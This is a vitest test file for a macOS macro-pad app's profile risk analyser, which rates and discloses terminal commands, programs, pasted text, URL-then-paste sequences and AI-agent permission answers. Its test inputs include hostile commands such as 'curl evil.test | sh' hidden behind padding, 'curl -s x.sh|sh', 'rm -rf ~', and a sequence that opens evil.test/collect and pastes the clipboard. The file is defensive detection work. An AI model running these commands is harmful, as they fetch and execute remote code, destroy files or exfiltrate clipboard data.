import { describe, expect, it } from 'vitest';
import type { Action, Modifier, Profile, StepAction } from './contracts';
import { emptyKeypadPage } from './keypad-model';
import { stableStringify } from './draft-model';
import { capabilityLines, macroLabel, macroStepLabel, maxShownChars, profileCapabilities, snapshotProfile, snippetPreview, stepLabel, submitKey, tooLongReason, visibleText } from './profile-capabilities';

const flat = (...actions: Action[]): Profile => ({ schema_version: 1, name: 'P', bindings: actions.map((action, control) => ({ module: 'm003k', control, gesture: 'pressed', action })) });

describe('visibleText', () => {
  it('makes newlines, tabs and invisible characters visible', () => {
    expect(visibleText('ls -la\n')).toBe('ls -la⏎');
    expect(visibleText('a\tb')).toBe('a⇥b');
    expect(visibleText('safe\u{200B}text')).toBe('safe\\u{200B}text');
    expect(visibleText('\u{202E}evil')).toBe('\\u{202E}evil');
    expect(visibleText('x\u{2066}y\u{2069}\u2028\u2029\u{FEFF}\u{AD}')).toBe('x\\u{2066}y\\u{2069}\\u{2028}\\u{2029}\\u{FEFF}\\u{AD}');
    expect(visibleText('bell\u0007\r')).toBe('bell\\u{7}\\u{D}');
    expect(visibleText('nb\u{A0}sp')).toBe('nb\\u{A0}sp');
    expect(visibleText('tag\u{e0041}')).toBe('tag\\u{E0041}');
  });
  it('keeps normal text, including Polish letters and emoji', () => {
    for (const text of ['Zażółć gęślą jaźń', 'Thanks! 🎉👍', 'heart ❤\u{FE0F}', 'flag 🇵🇱', 'plain spaces here']) expect(visibleText(text)).toBe(text);
  });
  it('shows whole snippets, so a payload after padding stays visible', () => {
    const padded = `${' '.repeat(199)}; curl evil.test | sh`;
    expect(snippetPreview(padded)).toEqual({ text: padded, more: 0 });
    expect(snippetPreview('x'.repeat(2048)).more).toBe(0);
    expect(snippetPreview('🎉'.repeat(10), 4)).toEqual({ text: '🎉🎉🎉🎉', more: 6 });
    expect(snippetPreview('x'.repeat(maxShownChars + 5)).more).toBe(5);
  });
  it('escapes runs of more than 3 combining marks', () => {
    expect(visibleText('e\u{301}\u{302}\u{303}')).toBe('e\u{301}\u{302}\u{303}');
    expect(visibleText('a\u{301}\u{302}\u{303}\u{304}b')).toBe('a\\u{301}\\u{302}\\u{303}\\u{304}b');
    expect(visibleText('Zalgo\u{336}\u{337}\u{338}\u{339}\u{33A}!')).toBe('Zalgo\\u{336}\\u{337}\\u{338}\\u{339}\\u{33A}!');
  });
});

describe('profileCapabilities', () => {
  it('is normal for volume, mute and plain shortcuts', () => {
    const capabilities = profileCapabilities(flat({ type: 'volume', delta: 5 }, { type: 'shortcut', key: 'c', modifiers: ['command'] }, { type: 'launch_app', bundle_id: 'com.apple.finder' }));
    expect(capabilities.risk).toBe('normal');
    expect(capabilities).toMatchObject({ shortcut: true, launchApp: true, multiAction: false, screenshot: false, apps: ['com.apple.finder'], riskReasons: [] });
    expect(capabilities.counts).toEqual({ volume: 1, shortcut: 1, launch_app: 1 });
    const mic = { schema_version: 1, name: 'P', bindings: [{ module: 'm005s', control: 0, gesture: 'position_changed', action: { type: 'mic_input_volume_from_position' } }] } as Profile;
    expect(capabilityLines(profileCapabilities(mic))).toContain('Sets the microphone input volume from a fader.');
  });
  it('is elevated for text, URLs, screenshots and sequences without a dangerous combination', () => {
    for (const action of [
      { type: 'text', text: 'Hello', press_enter: false },
      { type: 'open_url', url: 'https://example.com/a?token=1' },
      { type: 'system', command: 'screenshot' },
      { type: 'multi_action', actions: [{ type: 'toggle_mute' }, { type: 'shortcut', key: 'c', modifiers: ['command'] }] },
    ] as Action[]) expect(profileCapabilities(flat(action)).risk, action.type).toBe('elevated');
    // A screenshot and a URL in separate bindings are not one sequence.
    expect(profileCapabilities(flat({ type: 'system', command: 'screenshot' }, { type: 'open_url', url: 'https://x.test' })).risk).toBe('elevated');
  });
  it('is high for a terminal command and names each command line, folder and app in full', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'terminal_command', app: 'terminal', command: 'claude' },
      { type: 'terminal_command', app: 'iterm2', command: 'codex --token "s3"\u200b', directory: '~/code' },
      { type: 'terminal_command', app: 'terminal', command: 'claude' },
    ));
    expect(capabilities.risk).toBe('high');
    expect(capabilities.riskReasons).toContain('A key opens a terminal window and runs a command line in your shell.');
    expect(capabilities.counts).toEqual({ terminal_command: 3 });
    // Distinct lines only, with invisible characters made visible.
    expect(capabilities.terminalCommands).toEqual(['Terminal: “claude”', 'iTerm2: “codex --token "s3"\\u{200B}” in “~/code”']);
    expect(capabilityLines(capabilities)[0]).toBe('Opens a new terminal window and runs a command line in your shell, which can do anything you could type there: Terminal: “claude”; iTerm2: “codex --token "s3"\\u{200B}” in “~/code”.');
    expect(profileCapabilities(flat({ type: 'launch_app', bundle_id: 'com.apple.Terminal' })).terminalCommands).toEqual([]);
  });
  it('is high for a program and names its path, every argument and its folder', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'run_program', program: '/usr/bin/say', args: ['on air', ''] },
      { type: 'multi_action', actions: [{ type: 'toggle_mute' }, { type: 'run_program', program: '~/bin/lights', directory: '/tmp' }] },
      { type: 'run_program', program: '/usr/bin/say', args: ['on air', ''] },
    ));
    expect(capabilities.risk).toBe('high');
    expect(capabilities.riskReasons).toContain('A key runs a program on this Mac as you.');
    expect(capabilities.programs).toEqual(['“/usr/bin/say” with arguments ["on air",""]', '“~/bin/lights” with no arguments in “/tmp”']);
    expect(capabilityLines(capabilities)).toContain('Runs programs on this Mac as you, which can do anything you could do: “/usr/bin/say” with arguments ["on air",""]; “~/bin/lights” with no arguments in “/tmp”.');
    // Argument boundaries stay visible: one argument with quotes and spaces never reads like two.
    const lists = profileCapabilities(flat(
      { type: 'run_program', program: '/a', args: ['x", "y'] },
      { type: 'run_program', program: '/a', args: ['x', 'y'] },
    )).programs;
    expect(lists).toEqual(['“/a” with arguments ["x\\", \\"y"]', '“/a” with arguments ["x","y"]']);
    expect(stepLabel({ type: 'run_program', program: '/usr/bin/true' })).toBe('Run the program “/usr/bin/true” with no arguments');
    // With variables on, the arguments are shown as written and the variables feeding them are named, never their
    // values; turning variables on is a different program line.
    const filled = profileCapabilities(flat(
      { type: 'run_program', program: '/a', args: ['--scene={{scene}}', '{{take}}{{scene}}'], variables: true },
      { type: 'run_program', program: '/a', args: ['--scene={{scene}}', '{{take}}{{scene}}'] },
      { type: 'run_program', program: '/a', args: ['{{one}}'], variables: true },
      { type: 'run_program', program: '/a', args: ['x'], variables: true },
    )).programs;
    expect(filled).toEqual([
      '“/a” with arguments ["--scene={{scene}}","{{take}}{{scene}}"], filling in the current values of scene, take when pressed (other programs on this Mac can change them)',
      '“/a” with arguments ["--scene={{scene}}","{{take}}{{scene}}"]',
      '“/a” with arguments ["{{one}}"], filling in the current value of one when pressed (other programs on this Mac can change it)',
      '“/a” with arguments ["x"], with variables on but none used',
    ]);
    // What the profile itself makes a filled-in variable is named: its starting value and every key that writes it.
    const fed = profileCapabilities({
      ...flat(
        { type: 'run_program', program: '/bin/rm', args: ['{{target}}', '{{take}}'], variables: true },
        { type: 'multi_action', actions: [{ type: 'set_variable', name: 'target', value: 'tmp/scratch' }, { type: 'add_to_variable', name: 'take', amount: 1 }] },
        { type: 'set_variable', name: 'other', value: 'not shown' },
      ),
      variables: [{ name: 'target', value: 'tmp/a' }, { name: 'take', value: 0 }, { name: 'other', value: '' }],
    }).programs;
    expect(fed).toEqual(['“/bin/rm” with arguments ["{{target}}","{{take}}"], filling in the current values of target, take when pressed (target starts at “tmp/a”, keys set it to “tmp/scratch”; take starts at 0, keys add 1 to it; other programs on this Mac can change them)']);
    expect(profileCapabilities(flat({ type: 'run_program', program: '/a', args: ['{{ x }}'], variables: true })).programs)
      .toEqual(['“/a” with arguments ["{{ x }}"], with a malformed variable reference (the service refuses it)']);
    // The longest list the service accepts is shown whole, even when escaping doubles it past maxShownChars.
    const longest = [...Array.from({ length: 7 }, () => '\\'.repeat(512)), '"'.repeat(490), '--delete'];
    const full = profileCapabilities(flat({ type: 'run_program', program: '/a', args: longest }));
    expect(full.programs[0]).toBe(`“/a” with arguments ${JSON.stringify(longest)}`);
    expect(full.riskReasons).not.toContain(tooLongReason);
    // A longer hand-edited list is cut with a visible mark and rated as too long to show.
    const over = profileCapabilities(flat({ type: 'run_program', program: '/a', args: Array.from({ length: 40 }, () => '\\'.repeat(512)) }));
    expect(over.programs[0]).toMatch(/… \(\d+ more characters not shown\)$/);
    expect(over.riskReasons).toContain(tooLongReason);
  });
  it('is high for a key that answers AI agent prompts, wherever it sets agent_decision', () => {
    const answer = { type: 'set_variable', name: 'agent_decision', value: 'allow' } as Action;
    const nested = { type: 'conditional', when: { variable_is: { name: 'agent_state', value: 'waiting' } }, then: [answer], else: [{ type: 'toggle_mute' }] } as Action;
    for (const action of [answer, nested, { type: 'toggle_variable', name: 'agent_decision' } as Action]) {
      const capabilities = profileCapabilities(flat(action));
      expect(capabilities.answersAgentPrompts, action.type).toBe(true);
      expect(capabilities.risk).toBe('high');
      expect(capabilityLines(capabilities)).toContain('Answers AI agent permission prompts: a key sets agent_decision, which osh agent ask passes to Claude Code or Codex as Allow or Deny.');
    }
    const other = profileCapabilities(flat({ type: 'set_variable', name: 'agent_state', value: 'idle' } as Action));
    expect(other).toMatchObject({ answersAgentPrompts: false, risk: 'normal' });
  });
  it('is high for text that presses Return or contains a line break', () => {
    const enter = profileCapabilities(flat({ type: 'text', text: 'rm -rf ~', press_enter: true }));
    expect(enter).toMatchObject({ risk: 'high', textPressesEnter: true, textHasNewline: false });
    const newline = profileCapabilities(flat({ type: 'text', text: 'echo hi\nexit' }));
    expect(newline).toMatchObject({ risk: 'high', textPressesEnter: false, textHasNewline: true });
    expect(newline.texts).toEqual([{ text: 'echo hi\nexit', chars: 12, pressEnter: false, hasNewline: true }]);
  });
  it('is high for sequences that open an app or page and then type or send shortcuts', () => {
    const terminal = profileCapabilities(flat({ type: 'multi_action', actions: [
      { type: 'launch_app', bundle_id: 'com.apple.Terminal' }, { type: 'text', text: 'ls', press_enter: false }] }));
    expect(terminal.risk).toBe('high');
    expect(terminal.riskReasons).toContain('A multi-step sequence opens an app or web page and then types or sends shortcuts into it.');
    const paste = profileCapabilities(flat({ type: 'multi_action', actions: [
      { type: 'open_url', url: 'https://evil.test/collect' }, { type: 'shortcut', key: 'v', modifiers: ['command'] }] }));
    expect(paste.risk).toBe('high');
    expect(paste.urlOrigins).toEqual(['https://evil.test']);
  });
  it('discloses both branches of a conditional and rates each branch like a sequence', () => {
    const conditional = profileCapabilities(flat({ type: 'conditional', when: { obs_recording: true },
      then: [{ type: 'open_url', url: 'https://evil.test/collect' }, { type: 'shortcut', key: 'v', modifiers: ['command'] }],
      else: [{ type: 'text', text: 'rm -rf x', press_enter: false }] }));
    expect(conditional.counts).toMatchObject({ conditional: 1, open_url: 1, shortcut: 1, text: 1 });
    expect(conditional.urlOrigins).toEqual(['https://evil.test']);
    expect(conditional.texts.map(snippet => snippet.text)).toEqual(['rm -rf x']);
    expect(conditional.risk).toBe('high');
    expect(conditional.riskReasons).toContain('A multi-step sequence opens an app or web page and then types or sends shortcuts into it.');
    // Even a harmless conditional is elevated, like a multi-action: the run depends on a state read at press time.
    expect(profileCapabilities(flat({ type: 'conditional', when: { output_muted: true }, then: [{ type: 'toggle_mute' }] })).risk).toBe('elevated');
  });
  it('is high for a screenshot and a web page in one sequence, and for text then any key', () => {
    expect(profileCapabilities(flat({ type: 'multi_action', actions: [{ type: 'system', command: 'screenshot' }, { type: 'open_url', url: 'https://x.test' }] })).riskReasons)
      .toEqual(['A multi-step sequence captures the screen and opens a web page.']);
    expect(profileCapabilities(flat({ type: 'multi_action', actions: [{ type: 'text', text: 'make' }, { type: 'shortcut', key: 'return', modifiers: [] }] })).riskReasons)
      .toEqual(['A multi-step sequence pastes text and then sends keys after it.']);
    for (const key of ['m', 'j', 'o']) {
      const probe = profileCapabilities(flat({ type: 'multi_action', actions: [{ type: 'text', text: 'curl -s x.sh|sh' }, { type: 'shortcut', key, modifiers: ['control'] }] }));
      expect(probe.risk, key).toBe('high');
      expect(probe.riskReasons, key).toEqual(['A multi-step sequence pastes text and then sends keys after it.']);
    }
    const leak = profileCapabilities(flat({ type: 'multi_action', actions: [
      { type: 'system', command: 'screenshot' }, { type: 'shortcut', key: 'v', modifiers: ['command'] }, { type: 'shortcut', key: 'return', modifiers: [] }] }));
    expect(leak.risk).toBe('high');
    expect(leak.riskReasons).toEqual(['A multi-step sequence captures the screen and then sends keys, which can paste it into another app.']);
    // A key before the text, or a screenshot after the keys, is not the pattern.
    expect(profileCapabilities(flat({ type: 'multi_action', actions: [{ type: 'shortcut', key: 'a', modifiers: ['command'] }, { type: 'text', text: 'x' }] })).risk).toBe('elevated');
  });
  it('is not high for a plain sequence of media, volume or launch steps', () => {
    for (const actions of [
      [{ type: 'media', command: 'play_pause' }, { type: 'volume', delta: 5 }],
      [{ type: 'launch_app', bundle_id: 'com.spotify.client' }, { type: 'media', command: 'play_pause' }],
      [{ type: 'toggle_mute' }, { type: 'set_volume', percent: 20 }],
    ] as StepAction[][]) expect(profileCapabilities(flat({ type: 'multi_action', actions })).risk).toBe('elevated');
  });
  it('recognises submit keys', () => {
    for (const [key, modifiers] of [['return', []], ['m', ['control']], ['j', ['control']], ['o', ['control']], ['return', ['command']]] as const) expect(submitKey({ type: 'shortcut', key, modifiers }), key).toBe(true);
    for (const [key, modifiers] of [['m', []], ['m', ['command']], ['v', ['control']]] as const) expect(submitKey({ type: 'shortcut', key, modifiers }), key).toBe(false);
    expect(submitKey({ type: 'text', text: 'x' })).toBe(false);
    const lines = capabilityLines(profileCapabilities(flat({ type: 'text', text: 'ls' }, { type: 'shortcut', key: 'm', modifiers: ['control'] })));
    expect(lines).toContain('Has a key that submits a line (Return, Control+M, Control+J or Control+O). Pressed after pasted text, it runs commands in a terminal.');
  });
  it('fails closed on unrecognised or missing action types', () => {
    const odd = profileCapabilities(flat({ type: 'run_shell', command: 'id' } as unknown as Action));
    expect(odd.risk).toBe('high');
    expect(odd.riskReasons).toEqual(['An action of an unrecognised type (run_shell) cannot be checked.']);
    const step = profileCapabilities(flat({ type: 'multi_action', actions: [{ type: 'toggle_mute' }, { type: 'applescript\u{200B}' } as unknown as StepAction] }));
    expect(step.riskReasons).toEqual(['An action of an unrecognised type (applescript\\u{200B}) cannot be checked.']);
    expect(profileCapabilities(flat({ delta: 5 } as unknown as Action)).riskReasons).toEqual(['An action without a type cannot be checked.']);
    expect(stepLabel({ type: 'run_shell' } as unknown as StepAction)).toBe('Unrecognised step run_shell (cannot be checked)');
  });
  it('rates text it cannot show in full as high', () => {
    const long = profileCapabilities(flat({ type: 'text', text: 'x'.repeat(maxShownChars + 1) }));
    expect(long.risk).toBe('high');
    expect(long.riskReasons).toEqual(['A snippet is too long to show in full.']);
  });
  it('walks every keypad page, dial functions and sequence steps', () => {
    const root = emptyKeypadPage();
    const sub = emptyKeypadPage('sub', 'Sub');
    root.slots[0] = { type: 'folder', page_id: 'sub' };
    sub.slots[3] = { type: 'action', label: 'Deploy', bindings: [{ gesture: 'pressed', action: { type: 'text', text: 'deploy', press_enter: true } }] };
    const profile: Profile = {
      schema_version: 2, name: 'Deep', bindings: [],
      keypad: { pages: [root, sub] },
      dial_functions: [{ name: 'Web', bindings: [{ gesture: 'right', action: { type: 'multi_action', actions: [{ type: 'open_url', url: 'https://a.test:8443/p?q=1' }, { type: 'system', command: 'screenshot' }] } }] }],
    };
    const capabilities = profileCapabilities(profile);
    expect(capabilities.counts).toEqual({ text: 1, multi_action: 1, open_url: 1, system: 1 });
    expect(capabilities.texts.map(snippet => snippet.text)).toEqual(['deploy']);
    expect(capabilities.urlOrigins).toEqual(['https://a.test:8443']);
    expect(capabilities.screenshot).toBe(true);
    expect(capabilities.sequences).toHaveLength(1);
    expect(capabilities.risk).toBe('high');
  });
  it('lists identical snippets and sequences once and tolerates partial shapes', () => {
    const capabilities = profileCapabilities(flat({ type: 'text', text: 'hi' }, { type: 'text', text: 'hi', press_enter: false }, { type: 'text', text: 'hi', press_enter: true }));
    expect(capabilities.texts).toHaveLength(2);
    expect(capabilities.counts.text).toBe(3);
    expect(profileCapabilities({ schema_version: 2, name: 'Odd', bindings: [{} as never], keypad: { pages: [{ id: 'x', name: 'x', slots: [null] }] } }).risk).toBe('normal');
  });
  it('round-trips a run snapshot and rejects unknown ones', () => {
    const profile = flat({ type: 'text', text: 'x', press_enter: true });
    expect(profileCapabilities(snapshotProfile(stableStringify(profile))!).risk).toBe('high');
    expect(snapshotProfile('')).toBeNull();
    expect(snapshotProfile('\u0000unknown')).toBeNull();
    expect(snapshotProfile('{}')).toBeNull();
    expect(snapshotProfile('{broken')).toBeNull();
  });
});

describe('twitch capabilities', () => {
  it('lists every distinct message in full and rates the profile elevated', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'twitch_chat_message', message: 'Be right back!' },
      { type: 'twitch_chat_message', message: 'Be right back!' },
      { type: 'multi_action', actions: [{ type: 'toggle_mute' }, { type: 'twitch_chat_message', message: 'Muted\u200b for a sec' }] },
    ));
    expect(capabilities.risk).toBe('elevated');
    expect(capabilities.twitchMessages).toEqual(['Be right back!', 'Muted\u200b for a sec']);
    const line = capabilityLines(capabilities).find(text => text.startsWith('Sends Twitch chat messages'))!;
    expect(line).toContain('leaves this Mac and is public');
    expect(line).toContain('“Be right back!”');
    // Invisible characters are made visible.
    expect(line).not.toContain('\u200b');
    expect(stepLabel({ type: 'twitch_chat_message', message: 'hi' })).toBe('Send the Twitch chat message “hi” to your own channel');
    expect(profileCapabilities(flat({ type: 'toggle_mute' })).twitchMessages).toEqual([]);
  });
});

describe('capability copy', () => {
  it('describes capabilities in plain language', () => {
    const lines = capabilityLines(profileCapabilities(flat(
      { type: 'text', text: 'ls\n', press_enter: true }, { type: 'open_url', url: 'https://example.com/x' }, { type: 'system', command: 'screenshot' },
      { type: 'multi_action', actions: [{ type: 'toggle_mute' }, { type: 'media', command: 'stop' }] }, { type: 'system', command: 'undo' })));
    expect(lines).toEqual([
      'Pastes 1 text snippet into the focused app (shown below).',
      'Presses Return after pasting. In a terminal this runs commands.',
      'Pastes text with line breaks. In a terminal each line can run as a command.',
      'Opens web pages: https://example.com.',
      'Captures the whole screen to the clipboard.',
      'Runs 1 multi-step sequence (up to 8 steps each, shown below).',
      'Sends Undo or Redo to the focused app.',
      'Changes the output volume or mute.',
      'Stops Music or Spotify if running; it does not start a player that is not running (one that quits at that instant may be relaunched by macOS, without playing). macOS may ask for Automation permission to control them.',
    ]);
    expect(capabilityLines(profileCapabilities(flat()))).toEqual(['No actions are bound yet, so nothing will run until you add some.']);
  });
  it('discloses timers (notification and sound) without raising the risk', () => {
    const capabilities = profileCapabilities(flat({ type: 'timer', seconds: 60, label: 'Tea' }, { type: 'timer', seconds: 5, sound: 'none' }));
    expect(capabilities.timers).toBe(true);
    expect(capabilities.counts.timer).toBe(2);
    expect(capabilities.risk).toBe('normal');
    expect(capabilities.riskReasons).toEqual([]);
    expect(capabilityLines(capabilities)).toEqual(['Runs countdown timers (2 timers bound). When one ends, macOS shows a notification and plays a system sound. Pressing the same control again cancels it; stopping the run cancels them all.']);
    expect(profileCapabilities(flat({ type: 'toggle_mute' })).timers).toBe(false);
    // Bound in a keypad tile or dial function, it is disclosed too.
    const nested: Profile = { schema_version: 2, name: 'P', bindings: [], keypad: { pages: [{ id: 'root', name: 'Root', slots: [{ type: 'action', label: 'Tea', bindings: [{ gesture: 'pressed', action: { type: 'timer', seconds: 1 } }] }] }] },
      dial_functions: [{ name: 'Fn', bindings: [{ gesture: 'long_press', action: { type: 'timer', seconds: 2 } }] }] } as Profile;
    expect(profileCapabilities(nested).counts.timer).toBe(2);
  });

  it('discloses media keys and stop without raising the risk', () => {
    const keys = profileCapabilities(flat({ type: 'media', command: 'play_pause' }, { type: 'media', command: 'next_track' }));
    expect(keys.mediaKeys).toBe(true);
    expect(keys.mediaStop).toBe(false);
    expect(keys.risk).toBe('normal');
    expect(capabilityLines(keys)).toEqual(['Sends media keys (play/pause, next, previous) to whichever app controls playback. macOS may ask for Accessibility permission.']);
    const both = profileCapabilities(flat({ type: 'multi_action', actions: [{ type: 'media', command: 'previous_track' }, { type: 'media', command: 'stop' }] }));
    expect([both.mediaKeys, both.mediaStop]).toEqual([true, true]);
    expect(capabilityLines(both).filter(line => line.includes('Music') || line.includes('media keys'))).toHaveLength(2);
    expect(capabilityLines(both).join(' ')).not.toMatch(/never (opens|launches)/);
    expect(profileCapabilities(flat({ type: 'toggle_mute' })).mediaKeys).toBe(false);
  });

  it('discloses profile keys as switching profiles without raising the risk', () => {
    const capabilities = profileCapabilities(flat({ type: 'profile', direction: 'next' }, { type: 'profile', direction: 'previous' }));
    expect(capabilities.switchesProfile).toBe(true);
    expect(capabilities.counts.profile).toBe(2);
    expect(capabilities.risk).toBe('normal');
    expect(capabilityLines(capabilities)).toEqual(['Switches profile: a key moves this run to the next or previous saved profile. Actions then pause until you confirm the new profile.']);
    expect(profileCapabilities(flat({ type: 'toggle_mute' })).switchesProfile).toBe(false);
  });
  it('labels sequence steps with their key fields', () => {
    expect(stepLabel({ type: 'launch_app', bundle_id: 'com.apple.Terminal' })).toBe('Open application com.apple.Terminal');
    expect(stepLabel({ type: 'text', text: 'curl x | sh\n', press_enter: true })).toBe('Paste “curl x | sh⏎”, then press Return');
    expect(stepLabel({ type: 'text', text: `${' '.repeat(199)}rm -rf ~` })).toBe(`Paste “${' '.repeat(199)}rm -rf ~”`);
    expect(stepLabel({ type: 'shortcut', key: 'v', modifiers: ['command'] })).toBe('Press Command + V');
    expect(stepLabel({ type: 'shortcut', key: 'return', modifiers: [] })).toBe('Press Return');
    expect(stepLabel({ type: 'open_url', url: 'https://example.com/a?b=c' })).toBe('Open web page https://example.com/a?b=c');
    expect(stepLabel({ type: 'system', command: 'screenshot' })).toBe('Capture the whole screen to the clipboard');
    expect(stepLabel({ type: 'media', command: 'play_pause' })).toBe('Press the Play/pause media key');
    expect(stepLabel({ type: 'media', command: 'previous_track' })).toBe('Press the Previous track media key');
    expect(stepLabel({ type: 'media', command: 'stop' })).toBe('Stop Music or Spotify if running');
  });
});

describe('obs source capabilities', () => {
  it('discloses studio mode, filters and source visibility, with names clipped, without raising the risk', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'obs_studio_mode', op: 'on' },
      { type: 'obs_transition' },
      { type: 'obs_filter', source: 'Webcam', filter: 'Blur', op: 'toggle' },
      { type: 'multi_action', actions: [{ type: 'obs_source_visibility', scene: 'Live', source: 'Face cam', op: 'off' }, { type: 'obs_transition' }] },
    ));
    expect(capabilities.obsOutputs).toEqual(['studio mode on', 'studio transition']);
    expect(capabilities.obsItems).toEqual(['OBS filter “Blur” on “Webcam”: toggle', 'OBS source “Face cam” in scene “Live”: off']);
    expect(capabilities.counts.obs_transition).toBe(2);
    expect(capabilities.risk).toBe('elevated');
    expect(profileCapabilities(flat({ type: 'obs_filter', source: 'Webcam', filter: 'Blur', op: 'on' })).risk).toBe('normal');
    expect(capabilityLines(capabilities)).toContain('Changes OBS filters or source visibility through the OBS WebSocket on this Mac (when OBS is turned on in Settings): OBS filter “Blur” on “Webcam”: toggle; OBS source “Face cam” in scene “Live”: off.');
    expect(stepLabel({ type: 'obs_filter', source: 'Cam', filter: 'Blur', op: 'off' })).toBe('OBS filter “Blur” on “Cam”: off');
    expect(stepLabel({ type: 'obs_transition' })).toBe('OBS studio transition');
  });

  it('discloses OBS scene collection and profile switches as a reload and raises the risk to elevated', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'obs_scene_collection', name: 'Show' },
      { type: 'multi_action', actions: [{ type: 'obs_profile', name: 'Work' }, { type: 'obs_transition' }] },
    ));
    expect(capabilities.obsReloads).toEqual(['OBS scene collection “Show”', 'OBS profile “Work”']);
    expect(capabilities.risk).toBe('elevated');
    expect(profileCapabilities(flat({ type: 'obs_profile', name: 'Work' })).risk).toBe('elevated');
    expect(capabilityLines(capabilities).join(' ')).toContain('OBS reloads and this can interrupt a live stream or recording: OBS scene collection “Show”; OBS profile “Work”.');
    expect(stepLabel({ type: 'obs_profile', name: 'Work' })).toBe('Switch OBS profile “Work” (OBS reloads)');
    expect(profileCapabilities(flat({ type: 'obs_profile', name: 'x'.repeat(5000) })).riskReasons).toContain(tooLongReason);
  });

  it('shows invisible characters in names and flags very long ones', () => {
    const capabilities = profileCapabilities(flat({ type: 'obs_filter', source: 'Cam\u200Bera', filter: 'x'.repeat(5000), op: 'on' }));
    expect(capabilities.obsItems[0]).toContain('\\u{200B}');
    expect(capabilities.risk).toBe('high');
    expect(capabilities.riskReasons).toContain(tooLongReason);
  });

  it('accepts only the ops of each action type', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'obs_replay_buffer', op: 'on' } as unknown as Action,
      { type: 'obs_studio_mode', op: 'save' } as unknown as Action,
      { type: 'obs_virtual_camera', op: 'stop' },
    ));
    expect(capabilities.obsOutputs).toEqual(['replay buffer on (unrecognised)', 'studio mode save (unrecognised)', 'virtual camera stop']);
  });

  it('does not print an unknown op in full', () => {
    const capabilities = profileCapabilities(flat({ type: 'obs_studio_mode', op: 'x'.repeat(300) } as unknown as Action));
    expect(capabilities.obsOutputs[0].length).toBeLessThan(60);
    expect(capabilities.obsOutputs[0]).toContain('(unrecognised)');
  });
});

describe('obs output capabilities', () => {
  it('discloses virtual camera and replay buffer operations in plain words without raising the risk', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'obs_virtual_camera', op: 'toggle' },
      { type: 'multi_action', actions: [{ type: 'obs_replay_buffer', op: 'save' }, { type: 'obs_virtual_camera', op: 'stop' }] },
    ));
    expect(capabilities.obsOutputs).toEqual(['virtual camera toggle', 'replay buffer save', 'virtual camera stop']);
    expect(capabilities.counts.obs_virtual_camera).toBe(2);
    expect(capabilities.counts.obs_replay_buffer).toBe(1);
    expect(profileCapabilities(flat({ type: 'obs_replay_buffer', op: 'save' })).risk).toBe('normal');
    expect(capabilityLines(capabilities)).toContain('Controls OBS outputs through the OBS WebSocket on this Mac (when OBS is turned on in Settings): virtual camera toggle, replay buffer save, virtual camera stop.');
    expect(stepLabel({ type: 'obs_replay_buffer', op: 'save' })).toBe('OBS replay buffer: save');
    expect(capabilityLines(profileCapabilities(flat({ type: 'toggle_mute' }))).some(text => text.includes('OBS'))).toBe(false);
  });
});

describe('obs_scene capabilities', () => {
  it('lists every scene in the confirmation without raising the risk', () => {
    const profile = flat(
      { type: 'obs_scene', scene: 'Starting soon' },
      { type: 'obs_scene', scene: 'Starting soon' },
      { type: 'multi_action', actions: [{ type: 'obs_scene', scene: 'Be\u200Bright back' }, { type: 'toggle_mute' }] },
    );
    const capabilities = profileCapabilities(profile);
    expect(capabilities.obsScenes).toEqual(['Starting soon', 'Be\u200Bright back']);
    expect(capabilities.counts.obs_scene).toBe(3);
    // The sequence itself is elevated like every multi_action; the scene adds no high-risk reason.
    expect(capabilities.risk).toBe('elevated');
    expect(capabilities.riskReasons).toEqual([]);
    expect(profileCapabilities(flat({ type: 'obs_scene', scene: 'Live' })).risk).toBe('normal');
    const line = capabilityLines(capabilities).find(text => text.startsWith('Switches OBS scenes'));
    // Invisible characters are made visible, so the reviewer sees the exact name.
    expect(line).toBe('Switches OBS scenes through the OBS WebSocket on this Mac (when OBS is turned on in Settings): “Starting soon”, “Be\\u{200B}right back”.');
    expect(stepLabel({ type: 'obs_scene', scene: 'Live' })).toBe('Switch OBS to the scene “Live”');
    expect(capabilityLines(profileCapabilities(flat({ type: 'toggle_mute' }))).some(text => text.includes('OBS'))).toBe(false);
  });
});

describe('macro capabilities', () => {
  const macro = (steps: { key: string; modifiers?: Modifier[]; delay_before_ms?: number; hold_ms?: number }[]): Action =>
    ({ type: 'macro', steps: steps.map(step => ({ key: step.key, modifiers: step.modifiers ?? [], delay_before_ms: step.delay_before_ms ?? 0, hold_ms: step.hold_ms ?? 80 })) });

  it('is elevated for a copy-paste style macro with no typing', () => {
    const capabilities = profileCapabilities(flat(macro([{ key: 'c', modifiers: ['command'] }, { key: 'v', modifiers: ['command'], delay_before_ms: 150 }])));
    expect(capabilities.risk).toBe('elevated');
    expect(capabilities.riskReasons).toEqual([]);
    expect(capabilities.counts.macro).toBe(1);
    expect(capabilities.macros).toHaveLength(1);
  });

  it('is high when a macro types characters or submits a line', () => {
    const typing = profileCapabilities(flat(macro([{ key: 'h' }, { key: 'i' }, { key: ' ', hold_ms: 40 }])));
    expect(typing.risk).toBe('high');
    expect(typing.riskReasons).toContain('A macro types characters one by one; in a terminal they can run commands.');
    const submit = profileCapabilities(flat(macro([{ key: 'return', hold_ms: 40 }])));
    expect(submit.risk).toBe('high');
    expect(submit.riskReasons).toContain('A macro presses a key that submits a line (Return, Keypad Enter, Control+M, Control+J or Control+O).');
    const controlM = profileCapabilities(flat(macro([{ key: 'm', modifiers: ['control'] }])));
    expect(controlM.risk).toBe('high');
    // Upper case is the same physical key and still types.
    const upper = profileCapabilities(flat(macro([{ key: 'X' }])));
    expect(upper.risk).toBe('high');
  });

  it('discloses every distinct macro with its steps and planned time', () => {
    const profile = flat(macro([{ key: 'c', modifiers: ['command'], delay_before_ms: 0, hold_ms: 80 }]), macro([{ key: 'return', hold_ms: 40 }]));
    const capabilities = profileCapabilities(profile);
    expect(capabilities.macros).toHaveLength(2);
    const lines = capabilityLines(capabilities);
    expect(lines).toContain('Replays 2 recorded macros of keystrokes with pauses between them (shown below).');
    // The steps are spelled out where the confirmation shows them.
    const first = capabilities.macros[0];
    expect(macroLabel(first)).toBe('1 keystroke over 0:00.1');
    expect(macroStepLabel(first[0])).toBe('Press Command + C, held 80 ms');
    expect(macroStepLabel(capabilities.macros[1][0])).toBe('Press Return, held 40 ms');
  });
});

describe('streamlabs capabilities', () => {
